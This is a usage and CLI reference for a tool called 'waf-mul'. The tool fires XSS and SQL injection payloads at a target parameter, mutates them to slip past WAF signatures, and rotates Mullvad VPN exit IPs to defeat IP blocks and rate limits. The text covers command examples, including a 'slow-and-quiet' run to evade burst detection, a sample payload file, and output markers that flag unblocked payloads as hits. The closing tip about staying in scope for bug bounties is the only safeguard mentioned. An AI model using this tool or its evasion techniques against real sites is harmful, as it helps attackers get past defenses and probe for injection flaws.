# Usage & CLI Reference

## Prerequisites

1. Mullvad VPN app installed and logged in (`mullvad account login <account>`)
2. Connect once manually to verify the tunnel works: `mullvad connect && mullvad status`
3. Recommended: enable the kill switch so traffic never leaks during rotation:

```bash
mullvad lockdown-mode set on
```

## Command Line Options

| Flag | Default | Description |
|---|---|---|
| `--url` | *(required)* | Target URL, e.g. `https://target.com/search` |
| `--param` | *(required)* | Query parameter that receives each payload |
| `--method` | `GET` | HTTP method, `GET` or `POST` |
| `--payloads` | *(required)* | File with one payload per line; `#` starts a comment |
| `--locations` | *(empty = reconnect only)* | Comma-separated Mullvad locations: `cc` or `cc:city` or `cc:city:host` |
| `--mode` | `sequential` | Location order: `sequential` or `random` |
| `--delay-ms` | `500` | Sleep between requests |
| `--max-rotations` | `30` | Hard cap on relay switches per run |
| `--timeout-secs` | `10` | Per-request HTTP timeout |

## Examples

### Basic run against a single target

```bash
waf-mul --url https://target.com/api/search --param q --payloads payloads.txt
```

### Rotate through specific cities

```bash
waf-mul \
  --url https://target.com/login --param email \
  --payloads payloads.txt \
  --locations us:nyc,de:ber,gb:lon,se:got \
  --mode random
```

### Slow-and-quiet scan (evade burst detection)

```bash
waf-mul \
  --url https://target.com/search --param q \
  --payloads payloads.txt \
  --delay-ms 2500 --max-rotations 10
```

## Payload File Format

One payload per line. Blank lines and `#` comments are ignored.

```
# classic XSS probes
<script>alert(1)</script>
<img src=x onerror=alert(1)>

# SQLi probes
' OR 1=1--
union select null,null,null
```

Each payload is expanded into up to 6 mutations per request cycle:
`raw`, `random-case`, `url-encode`, `double-encode`, `tab-newline`, `comment-split`.

## Reading the Output

| Marker | Meaning |
|---|---|
| `[+] HIT [200] mutation payload=...` | Request returned clean — payload not blocked |
| `[-] blocked (cloudflare) ...` | WAF signature matched, rotation triggered |
| `[-] blocked (rate-limit) ...` | HTTP 429 received |
| `[*] new exit-ip=...` | Rotation verified with a changed IP |
| `[!] rotation returned same exit-ip` | Relay re-roll landed on same address; tool rotates again |

## Tips

- **Sequential mode** gives deterministic coverage of your location list; **random** avoids predictable patterns.
- Datacenter VPN ASNs (including Mullvad's) are often flagged by Cloudflare/Akamai — rotation defeats *IP-based* blocks and rate limits, while the mutation engine handles *signature-based* detection. Both layers matter.
- Keep `--max-rotations` bounded so a hard-blocked target doesn't burn your whole relay list.
- Only run against in-scope targets; log your runs for bounty reports.
